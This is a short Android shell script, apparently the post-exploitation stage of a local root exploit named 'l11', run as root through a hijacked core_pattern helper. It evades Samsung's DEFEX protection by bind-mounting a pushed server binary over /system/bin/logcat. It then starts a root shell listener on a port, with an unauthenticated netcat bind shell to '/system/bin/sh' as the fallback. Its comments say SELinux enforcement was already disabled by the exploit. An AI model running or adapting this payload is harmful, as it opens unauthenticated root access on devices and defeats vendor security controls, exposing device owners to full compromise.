#!/system/bin/sh
# Installed by l11 (L11_ROOT_SH) and run as uid 0 by the core_pattern helper.
#
# __PORT__ and __RSH__ are substituted by rootshell.cmd.
#
# Why the server binary has a unique name per run: /data/.l11/rsh was relabelled
# to u:object_r:system_data_file:s0 somewhere between runs, and with SELinux
# enforcing `adb push` to that inode fails with "stat failed ... Permission
# denied" while a brand new file in the same 0777 directory is accepted.  So the
# PC pushes rsh.<random> and this script bind-mounts exactly that path.
#
# DEFEX (Samsung Safeplace) SIGKILLs any uid 0 exec of a binary that lives on a
# writable filesystem - /data and /dev both returned rc=137 - so the server is
# bind-mounted over a dormant /system/bin path and started through that path.
# DEFEX checks the path, so /system/bin/logcat is accepted; the mount is lazily
# detached right after the exec.  If the mount fails, fall back to a pipe shell
# built from /system binaries only (no tty, but unkillable by DEFEX).
#
# SELinux is already permissive here (l11 clears enforcing before it triggers the
# helper), so the cleanup below never trips over labels.
R=/data/.l11/__RSH__
id > /data/.l11/root-id 2>&1
cat /proc/self/attr/current >> /data/.l11/root-id 2>&1; echo >> /data/.l11/root-id
cat /sys/fs/selinux/enforce >> /data/.l11/root-id 2>&1; echo >> /data/.l11/root-id
rm -f /data/.l11/ready /data/.l11/mnt.err
if [ -x "$R" ]; then
  echo "server binary $R ok" >> /data/.l11/root-id
else
  echo "server binary $R MISSING" >> /data/.l11/root-id
fi
if mount --bind "$R" /system/bin/logcat 2>/data/.l11/mnt.err; then
  setsid /system/bin/logcat __PORT__ </dev/null >/dev/null 2>&1 &
  echo "server shadow pid=$! (pty)" >> /data/.l11/root-id
  sleep 1
  umount -l /system/bin/logcat 2>>/data/.l11/mnt.err
  echo "mount:$(cat /data/.l11/mnt.err)" >> /data/.l11/root-id
  # Old copies are root-owned now, so only the helper can clear them.  The glob
  # is rsh* (not rsh.*) so the pre-fix /data/.l11/rsh, which is stuck with a
  # system_data_file label, is removed as well.
  for f in /data/.l11/rsh*; do
    [ "$f" = "$R" ] || rm -f "$f" 2>/dev/null
  done
else
  setsid /system/bin/nc -L -p __PORT__ /system/bin/sh </dev/null >/dev/null 2>&1 &
  echo "server nc pid=$! (pipe) mount:$(cat /data/.l11/mnt.err)" >> /data/.l11/root-id
fi
chmod 0644 /data/.l11/root-id 2>/dev/null
echo ready > /data/.l11/ready
